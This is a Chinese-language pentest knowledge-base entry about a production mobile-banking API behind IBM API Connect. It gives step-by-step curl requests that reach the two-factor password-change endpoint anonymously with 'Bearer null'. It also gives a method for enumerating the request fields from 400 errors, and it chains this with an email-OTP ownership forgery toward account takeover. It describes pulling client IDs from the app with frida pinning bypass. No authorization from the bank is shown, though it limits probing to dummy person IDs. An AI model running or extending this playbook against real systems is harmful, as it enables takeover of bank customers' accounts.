# 移动银行 BFF PUT /individuo/clave-doble-factor：缺用户 JWT 门，匿名直达改密 DTO

> 产品面：IBM API Connect / DataPower 数据面（只校验 `X-IBM-Client-Id`，无需 secret）
> + 移动银行 App BFF（`/canales-individuos/mobile-individuos/v1.0/individuo/*`）。
> 本条与「App APK 明文契约泄露」条目（kb:mobile-apk-unhardened-flutter-libapp-plaintext-contract-rsa）
> 互补：那条给出端点名与信封算法，本条证明**该端点在现网匿名可达且能逐字段定标 DTO**。

## 1. 结论

```
PUT /<org>/<catalog>/public/canales-individuos/mobile-individuos/v1.0/individuo/clave-doble-factor
```

- `authorization: Bearer null`、`sessionid` 为空时**不被 401 拦截**，直接进入应用层 DTO 校验；
- 该端点正是 App「改/设双因子密码」的写面，攻击者可通过 400 报错的字段名**逐字段反推服务端 DTO**；
- 同 BFF 同组头下的 `individuo/usuario-clave`、`individuo/datos-personales` 一律 401
  → 证明是该端点**单点漏鉴权**（broken access control / missing user JWT gate），不是网关整体放行；
- 与同 BFF 的匿名邮箱 OTP 归属伪造（`verificar/mail` + `verificar/otp`，kb:ibm-apic-mobile-bff-verificar-otp-real-persona-email-ownersh）
  叠加，构成「匿名 OTP 校验 → 改双因子密码 → 账户接管」的完整前置；
- **尚未证明利用链末段**：`doble_factor` 对象内的 `challenge`/`token` 等子字段未定标，
  且按红线未对真实客户执行实际改密。

## 2. 前置条件

1. 目标为 IBM APIC 数据面：`https://<api-host>/<org>/<catalog>/public/...`，公网可达；
2. 一个有效 `X-IBM-Client-Id`（uuid4 形态）。来源：App 运行时抓包（AVD + frida 去 pin + mitmdump），
   或 `strings -a apk/lib/*/libapp.so`。**不需要** `X-IBM-Client-Secret`；
3. 无需任何用户账号、Cookie、JWT；`authorization: Bearer null` 即可；
4. `id_persona` 任意数值（测试用 `0`，避免触碰真实客户）；
5. 客户端头沿用 App 抓包原值：`x-canal: MOBI`、`x-usuario: <抓包值>`、`app-version: <抓包版本>`；
6. 必须 `curl --noproxy '*'`（Python 用 `trust_env=False`），否则代理页会造出假 400/假 401；
   间隔 ≥3s，不要对写面连发。

## 3. 复现步骤

### 3.1 一击判定：匿名请求进入 DTO 校验

```bash
curl -sS --noproxy '*' -i \
  -X PUT 'https://<API_HOST>/<org>/<catalog>/public/canales-individuos/mobile-individuos/v1.0/individuo/clave-doble-factor' \
  -H 'x-ibm-client-id: <REDACTED_CLIENT_ID>' \
  -H 'x-canal: MOBI' \
  -H 'x-usuario: <抓包值>' \
  -H 'app-version: <抓包版本>' \
  -H 'authorization: Bearer null' \
  -H 'sessionid: ' \
  -H 'content-type: application/json' \
  --data '{"id_persona":0,"nueva_contrasenna":"Abc12345","doble_factor":{"mean":"EMAIL"}}'
```

命中回显：

```
HTTP/1.1 400 Bad Request
{"origen":"doubleFactor.mean","detalle":"Debe especificar: el medio del doble factor."}
```

要点：**没有 401 / "El token ha expirado o no es válido"**，且报错已推进到嵌套字段 `doubleFactor.mean`，
说明 `id_persona` 与 `nueva_contrasenna` 两个字段已被服务端正确识别并按 personId/newPassword 绑定。

### 3.2 字段定标（用 400 报错穷举 DTO）

保持同一请求，替换 body 里的候选字段名：

| 提交字段名 | 结果 | 说明 |
|---|---|---|
| `newPassword` / `nueva_clave` / `clave_nueva` / `nueva_contrasena` | 报 `newPassword` NotBlank | 不是服务端字段名 |
| `nueva_contrasenna`（双 n） | 该报错消失 | **正确字段名**（服务端内部名 newPassword） |
| 缺 `doble_factor` | 报 `doubleFactor no puede ser null` | 对象必填 |
| `doble_factor`（正确） | 报缺 `mean` | 暴露嵌套必填子字段 |

结论：服务端 DTO = `{ id_persona → personId, nueva_contrasenna → newPassword,
doble_factor: { mean: <双因子介质> } }`。

### 3.3 对照实验（排除「网关整体放行」误判）

同一组头（`authorization: Bearer null`、`sessionid:` 空）：

```
GET .../v1.0/individuo/usuario-clave?id_persona=<n>
→ 401 {"message":"El token ha expirado o no es válido (/v1.0/individuo/usuario-clave)"}

GET .../v1.0/individuo/datos-personales
→ 401

GET .../v1.0/individuo/clave-doble-factor
GET .../v1.0/individuo/clave-canales
→ 405 Method Not Allowed（写方法才是入口）
```

一个 401、一个 400 进入业务层 → 单端点鉴权缺失成立。

### 3.4 叠加前置：匿名邮箱 OTP 归属伪造（同 BFF）

```
POST .../v1.0/mensajes/verificar/mail
{"correo_electronico":"<自控邮箱>","id_persona":"<真实 persona>"}
→ 201 {"id_mensaje":<n>,"estado":"PENDIENTE_ENVIO"}

POST .../v1.0/mensajes/verificar/otp
{"token_otp":"<自控邮箱收到的 6 位码>","id_persona":"<同一 persona>","medio":"EMAIL"}
→ 201 {"estado_validacion":"UTILIZADO"}
```

即匿名者已能让服务端认为「该 persona 拥有攻击者邮箱」，为改密链提供授权前置。

### 3.5 其它可达性观察

```
PATCH .../v1.0/individuo/clave-canales {"id_persona":0,"clave":"Abc12345"}
→ 400 / 0B（可达、非 401，DTO 待继续定标）

POST .../v1.0/autenticar/usuario-clave
POST .../v3/usuarios
→ 404（该 APIC 产品未暴露登录面）
```

## 4. 判据速查

| 现象 | 含义 |
|---|---|
| PUT `individuo/clave-doble-factor` → 400 + 字段级 `origen/detalle` | **本条核心**：无用户 JWT 门，进入了应用层 DTO 校验 |
| 同组头 GET `individuo/usuario-clave` → 401 `El token ha expirado o no es válido` | 正常的 JWT 门对照，排除网关整体放行 |
| GET `individuo/clave-doble-factor` / `clave-canales` → 405 | 方法不对；写方法才是入口 |
| 401 / 96B `Invalid client id or secret.` | 未过 APIC 客户端门（缺/错 client-id） |
| 406 / `No están completos todos los headers requeridos` | 已过门，缺渠道/设备头 |
| 404 `API not found for requested URI` | org/catalog/路径写错，不是鉴权拒绝 |
| 400 报 `newPassword` NotBlank | 字段名没猜对，继续换候选（见 3.2） |

## 5. 常见失败原因

1. **只看状态码不看 body**：400 被误当「被拦了」。必须看 `origen/detalle` 是否已推进到业务字段；
2. **用错误字段名下结论**：字段名不对时服务端同样 400，但报的是 `newPassword NotBlank`，会误判为「端点不可用」；
3. **缺 `x-canal`/`x-usuario`/`app-version`**：406 头缺失，到不了应用层；
4. **走了系统代理**：代理页造成假 400/假 401；
5. **对真实客户直接改密**：既越红线，也会让「400 探测」结论污染成真实写操作。全程只用 `id_persona=0` 或合成 persona；
6. **把本条当「已接管」**：`doubleFactor` 内的 challenge/token 未定标，末段未验证。

## 6. 边界与红线

- 只做 400 级无副作用探测：`id_persona=0`、假口令、假 `mean`；
- 验证 DTO 定标无需触碰真实客户；末段（改密是否真正生效）应在合成/无效 persona 上验证，
  或取得明确授权后再做；
- 证伪条件：补齐 `doble_factor` 内 `challenge`/`token` 后，对真实 persona 返回 401/403；
  或邮箱 OTP 的 `UTILIZADO` 状态不被该改密端点接受 → 「OTP→改密接管」链不成立。